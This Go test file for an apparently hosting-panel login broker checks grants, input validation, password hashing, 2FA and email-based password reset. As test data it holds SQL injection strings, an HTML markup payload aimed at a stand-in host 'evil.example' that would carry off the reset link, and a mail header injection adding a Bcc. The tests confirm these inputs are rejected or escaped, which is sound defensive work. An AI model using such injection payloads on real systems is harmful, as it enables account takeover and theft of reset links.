package broker

import (
	"errors"
	"strings"
	"testing"
	"time"

	"opencli/internal/grant"
	"opencli/internal/totp"
	"opencli/internal/werkzeug"
)

// credSetup records the writes, and returns a login's grant for ana
func credSetup(t *testing.T) (*[]string, string) {
	grantSetup(t)
	var sqls []string
	old := exec1
	exec1 = func(s string) error { sqls = append(sqls, s); return nil }
	t.Cleanup(func() { exec1 = old })
	resets.m, resets.sent = map[string]pendingReset{}, map[int]time.Time{}
	g, err := grant.Sign(grant.New("ana", 1, grant.Full, "password", time.Now()))
	if err != nil {
		t.Fatal(err)
	}
	return &sqls, g
}

func TestLoginChangesNeedTheAccountsGrant(t *testing.T) {
	sqls, g := credSetup(t)
	sign := func(c grant.Claims) string { s, _ := grant.Sign(c); return s }
	expired := grant.New("ana", 1, grant.Full, "password", time.Now().Add(-48*time.Hour))
	reqs := func(g string) []AuthRequest {
		return []AuthRequest{
			{Op: "set-password", Grant: g, Secret: "New-pass-123"},
			{Op: "set-email", Grant: g, Email: "a@example.com"},
			{Op: "2fa-setup", Grant: g},
			{Op: "2fa-pending", Grant: g},
			{Op: "2fa-off", Grant: g},
			{Op: "passkey-add", Grant: g, NewPasskey: &NewPasskey{Name: "k", CredID: "abc", PublicKey: "def"}},
			{Op: "mcp-add", Grant: g, NewToken: &MCPToken{Name: "t", Prefix: "op_mcp_abc", Hash: strings.Repeat("a", 64), Mode: "full"}},
			{Op: "php-version", Grant: g, Domain: "ana.example.com", Code: "8.4"},
		}
	}
	for name, bad := range map[string]string{
		"none": "", "made up": "g1.eyJ1IjoiYW5hIn0.AAAA", "changed": g[:len(g)-4] + "AAAA",
		"half":       sign(grant.New("ana", 1, grant.Half, "password", time.Now())),
		"expired":    sign(expired),
		"other id":   sign(grant.New("ana", 9, grant.Full, "password", time.Now())),
		"token":      sign(grant.New("ana", 1, grant.Full, "mcp", time.Now())),
		"autoupdate": sign(grant.New("ana", 1, grant.Full, "autoupdate", time.Now())),
	} {
		for _, r := range reqs(bad) {
			if rep := Auth(r); rep.Err == "" {
				t.Errorf("%s with a %s grant went through", r.Op, name)
			}
		}
	}
	if len(*sqls) != 0 {
		t.Fatalf("refused requests wrote: %q", *sqls)
	}
	for _, r := range reqs(g) {
		if rep := Auth(r); rep.Err != "" {
			t.Errorf("%s: %s", r.Op, rep.Err)
		}
	}
	for _, s := range *sqls {
		if !strings.Contains(s, "id = 1") && !strings.Contains(s, "VALUES (1, ") {
			t.Errorf("not ana's row: %s", s)
		}
	}
}

func TestLoginChangesRefuseBadValues(t *testing.T) {
	sqls, g := credSetup(t)
	ok := MCPToken{Name: "t", Prefix: "p", Hash: strings.Repeat("a", 64), Mode: "full"}
	tok := func(f func(*MCPToken)) *MCPToken { m := ok; f(&m); return &m }
	for _, r := range []AuthRequest{
		{Op: "set-password", Secret: ""},
		{Op: "set-password", Secret: strings.Repeat("a", 5000)},
		{Op: "set-email", Email: "x"},
		{Op: "set-email", Email: "Ana <a@example.com>"},
		{Op: "passkey-add"},
		{Op: "passkey-add", NewPasskey: &NewPasskey{Name: "k", CredID: "a'b", PublicKey: "x"}},
		{Op: "mcp-add"},
		{Op: "mcp-add", NewToken: tok(func(m *MCPToken) { m.Hash = "x" })},
		{Op: "mcp-add", NewToken: tok(func(m *MCPToken) { m.Mode = "root" })},
		{Op: "mcp-add", NewToken: tok(func(m *MCPToken) { m.Features = "a'); DROP" })},
		{Op: "php-version", Domain: "bob.example.com", Code: "8.4"},
		{Op: "php-version", Domain: "ana.example.com", Code: "8.4'; x"},
		{Op: "make-admin"},
	} {
		r.Grant = g
		if rep := Auth(r); rep.Err == "" {
			t.Errorf("%+v went through", r)
		}
	}
	if len(*sqls) != 0 {
		t.Fatalf("wrote %q", *sqls)
	}
	// a quote in a name stays inside its literal
	Auth(AuthRequest{Op: "mcp-add", Grant: g, NewToken: tok(func(m *MCPToken) { m.Name = `x', 1) -- \` })})
	if len(*sqls) != 1 || !strings.Contains((*sqls)[0], `'x\', 1) -- \\'`) {
		t.Fatalf("%q", *sqls)
	}
}

func TestSetPasswordHashWorks(t *testing.T) {
	sqls, g := credSetup(t)
	if r := Auth(AuthRequest{Op: "set-password", Grant: g, Secret: "New-pass-123"}); r.Err != "" {
		t.Fatal(r.Err)
	}
	_, h, _ := strings.Cut((*sqls)[0], "password = '")
	h, _, _ = strings.Cut(h, "'")
	if !werkzeug.Check(h, "New-pass-123") || werkzeug.Check(h, "other") {
		t.Fatalf("hash %s", h)
	}
	if !strings.Contains((*sqls)[1], "DELETE FROM mcp_tokens WHERE user_id = 1") {
		t.Fatal("tokens survived")
	}
	exec1 = func(string) error { return errors.New("down") }
	if r := Auth(AuthRequest{Op: "set-password", Grant: g, Secret: "New-pass-123"}); r.Err == "" {
		t.Fatal("a failed write reported as saved")
	}
}

func TestTwofaPendingAndConfirm(t *testing.T) {
	sqls, _ := credSetup(t)
	g, _ := grant.Sign(grant.New("bob", 2, grant.Full, "password", time.Now()))
	// bob's 2FA is on: the key must not come out again
	if r := Auth(AuthRequest{Op: "2fa-pending", Grant: g}); r.Err != "" || r.Secret != "" {
		t.Fatalf("%+v", r)
	}
	if r := Auth(AuthRequest{Op: "2fa-confirm", Grant: g, Code: "abc"}); r.Err == "" {
		t.Fatal("wrong code confirmed")
	}
	c, _ := totp.Code("JBSWY3DPEHPK3PXP", time.Now())
	if r := Auth(AuthRequest{Op: "2fa-confirm", Grant: g, Code: c}); r.Err != "" || len(*sqls) != 1 {
		t.Fatalf("%+v %q", r, *sqls)
	}
}

func TestResetByEmail(t *testing.T) {
	sqls, _ := credSetup(t)
	oldSend, oldNow, oldMail, oldOn := sendReset, now, lookupEmail, resetsOn
	resetsOn = func() bool { return true }
	sent := make(chan [2]string, 4)
	sendReset = func(to, tok string, _ texts) { sent <- [2]string{to, tok} }
	lookupEmail = func(e string) (account, string, bool) {
		if strings.EqualFold(e, "ana@example.com") {
			a, _ := lookupAccount("ana")
			return a, "ana@example.com", true
		}
		return account{}, "", false
	}
	t.Cleanup(func() { sendReset, now, lookupEmail, resetsOn = oldSend, oldNow, oldMail, oldOn })

	r := Auth(AuthRequest{Op: "reset-request", Email: "ANA@example.com"})
	if r.Err != "" || r.Secret != "" || r.Grant != "" {
		t.Fatalf("%+v", r)
	}
	m := <-sent
	if m[0] != "ana@example.com" || len(m[1]) < 40 {
		t.Fatalf("%q", m)
	}
	if r := Auth(AuthRequest{Op: "reset-request", Email: "ana@example.com"}); r.Err != "cooldown" {
		t.Fatalf("second mail right away: %+v", r)
	}
	if r := Auth(AuthRequest{Op: "reset-use", Secret: "guess", Code: "New-pass-123"}); r.Err != "invalid" || len(*sqls) != 0 {
		t.Fatalf("%+v %q", r, *sqls)
	}
	if r := Auth(AuthRequest{Op: "reset-check", Secret: m[1]}); r.Err != "" || r.User != "ana" {
		t.Fatalf("%+v", r)
	}
	if r := Auth(AuthRequest{Op: "reset-use", Secret: m[1], Code: "New-pass-123"}); r.Err != "" {
		t.Fatalf("%+v", r)
	}
	if !strings.Contains(strings.Join(*sqls, ""), "DELETE FROM user_passkeys WHERE user_id = 1") {
		t.Fatal("passkeys survived a reset")
	}
	if r := Auth(AuthRequest{Op: "reset-use", Secret: m[1], Code: "New-pass-456"}); r.Err == "" {
		t.Fatal("a link used twice")
	}
	now = func() time.Time { return time.Now().Add(6 * time.Minute) }
	Auth(AuthRequest{Op: "reset-request", Email: "ana@example.com"})
	m = <-sent
	now = func() time.Time { return time.Now().Add(30 * time.Minute) }
	if r := Auth(AuthRequest{Op: "reset-use", Secret: m[1], Code: "New-pass-456"}); r.Err != "expired" {
		t.Fatalf("%+v", r)
	}
}

// a panel that was taken over picks the words, they mustn't carry the link to another server
func TestResetMailWordsCantTakeTheLink(t *testing.T) {
	evil := `"><img src='https://evil.example/?x=`
	tr := texts{"Reset password": evil, "Click the button below to reset your password:": evil, "Password Reset Requested": evil}
	b, err := renderReset(resetEmailHTML, map[string]any{"Title": tr.Get("Password Reset Requested"), "ResetLink": "https://p.example.com/reset_password/tok",
		"Hostname": "p.example.com", "LoginURL": "https://p.example.com/login", "IsEnterprise": true, "T": tr})
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(b, "<img src='https://evil") || strings.Contains(b, `"><img`) {
		t.Fatalf("markup got through:\n%s", b)
	}
	if n := strings.Count(b, "https://p.example.com/reset_password/tok"); n != 2 {
		t.Fatalf("link %d times", n)
	}
	if s := line("a\r\nBcc: x@evil.example"); strings.ContainsAny(s, "\r\n") {
		t.Fatalf("header break: %q", s)
	}
}
